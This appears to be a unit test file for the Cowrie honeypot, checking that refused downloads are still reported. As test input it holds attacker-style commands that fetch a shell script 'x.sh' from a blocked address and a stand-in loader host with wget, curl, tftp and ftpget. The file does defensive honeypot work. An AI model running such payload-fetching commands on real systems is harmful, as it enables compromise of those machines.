# SPDX-FileCopyrightText: 2026 Steve Freegard
#
# SPDX-License-Identifier: BSD-3-Clause

# ABOUTME: Tests that a download the honeypot declines to attempt is still
# ABOUTME: reported: rate limit, blocked address and unresolved name, per command.

from __future__ import annotations

import os
import tempfile
import unittest
from typing import Any
from unittest.mock import patch

from twisted.internet import defer

from cowrie.commands import curl as curl_module
from cowrie.commands import ftpget as ftpget_module
from cowrie.commands import tftp as tftp_module
from cowrie.commands import wget as wget_module
from cowrie.core.download import NOT_ALLOWED, NOT_RESOLVED, RATE_LIMITED
from cowrie.shell.protocol import HoneyPotInteractiveProtocol
from cowrie.test.eventcapture import capture_events
from cowrie.test.fake_server import FakeAvatar, FakeServer
from cowrie.test.fake_transport import FakeTransport

os.environ["COWRIE_HONEYPOT_DATA_PATH"] = "data"
os.environ["COWRIE_HONEYPOT_DOWNLOAD_PATH"] = tempfile.gettempdir()
os.environ["COWRIE_SHELL_FILESYSTEM"] = "src/cowrie/data/fs.pickle"

FAILED = "cowrie.session.file_download.failed"

# A private address: communication_allowed() refuses it without any lookup.
BLOCKED = "10.11.12.13"

# (command line, the URL the event must carry, module, rate limiter attribute)
CASES: tuple[tuple[str, str, Any, str], ...] = (
    (
        f"wget -q http://{BLOCKED}:8080/bins/x.sh",
        f"http://{BLOCKED}:8080/bins/x.sh",
        wget_module,
        "wget_rate_limiter",
    ),
    (
        f"curl -s -O http://{BLOCKED}/bins/x.sh",
        f"http://{BLOCKED}/bins/x.sh",
        curl_module,
        "curl_rate_limiter",
    ),
    (
        f"tftp -g -r x.sh {BLOCKED}",
        f"tftp://{BLOCKED}:69/x.sh",
        tftp_module,
        "tftp_rate_limiter",
    ),
    (
        f"ftpget -u bob -p secret -P 2121 {BLOCKED} x.sh pub/x.sh",
        f"ftp://bob:secret@{BLOCKED}:2121/pub/x.sh",
        ftpget_module,
        "ftpget_rate_limiter",
    ),
)


class RefusedDownloadTests(unittest.TestCase):
    """A session that asks for a URL has shown its hand whether or not the
    honeypot goes on to fetch it. The refusals used to end the command with a
    log line only, so the URL never reached the outputs."""

    def setUp(self) -> None:
        self.proto = HoneyPotInteractiveProtocol(FakeAvatar(FakeServer()))
        self.tr = FakeTransport("", "31337")
        self.proto.makeConnection(self.tr)
        self.tr.clear()
        self.events = capture_events(self.proto)
        # The limiters are module state shared by the whole suite: keep the
        # requests other tests made to these hosts from counting here.
        for _line, _url, module, limiter in CASES:
            patcher = patch.object(getattr(module, limiter), "check", return_value=True)
            patcher.start()
            self.addCleanup(patcher.stop)

    def tearDown(self) -> None:
        self.proto.connectionLost()

    def run_line(self, line: str) -> list[dict[str, Any]]:
        del self.events[:]
        self.proto.lineReceived(line.encode() + b"\n")
        # The command is over: nothing is left waiting on the network.
        self.assertEqual(len(self.proto.cmdstack), 1, line)
        failed = [e for e in self.events if e["eventid"] == FAILED]
        return failed

    def test_blocked_address_is_reported(self) -> None:
        for line, url, _module, _limiter in CASES:
            with self.subTest(line=line):
                failed = self.run_line(line)
                self.assertEqual([e["url"] for e in failed], [url])
                self.assertEqual(failed[0]["error"], NOT_ALLOWED)
                self.assertEqual(failed[0]["session"], "test0000")

    def test_rate_limited_host_is_reported(self) -> None:
        for line, url, module, limiter in CASES:
            with (
                self.subTest(line=line),
                patch.object(getattr(module, limiter), "check", return_value=False),
            ):
                failed = self.run_line(line)
                self.assertEqual([e["url"] for e in failed], [url])
                self.assertEqual(failed[0]["error"], RATE_LIMITED)

    def test_tftp_unresolved_name_is_reported(self) -> None:
        with patch.object(
            tftp_module.reactor,
            "resolve",
            lambda _name: defer.fail(Exception("no such name")),
        ):
            failed = self.run_line("tftp -g -r x.sh loader.example:6969")
        self.assertEqual(
            [(e["url"], e["error"]) for e in failed],
            [("tftp://loader.example:6969/x.sh", NOT_RESOLVED)],
        )

    def test_no_event_without_a_url(self) -> None:
        """Usage errors name no URL and report nothing."""
        for line in ("wget", "curl", "tftp", "ftpget"):
            with self.subTest(line=line):
                self.assertEqual(self.run_line(line), [])

    def test_message_is_formatted_from_the_event(self) -> None:
        failed = self.run_line(CASES[0][0])
        event = failed[0]
        self.assertEqual(
            event["message"],
            f"Attempt to download file(s) from URL ({CASES[0][1]}) failed: "
            f"{NOT_ALLOWED}",
        )


if __name__ == "__main__":
    unittest.main()
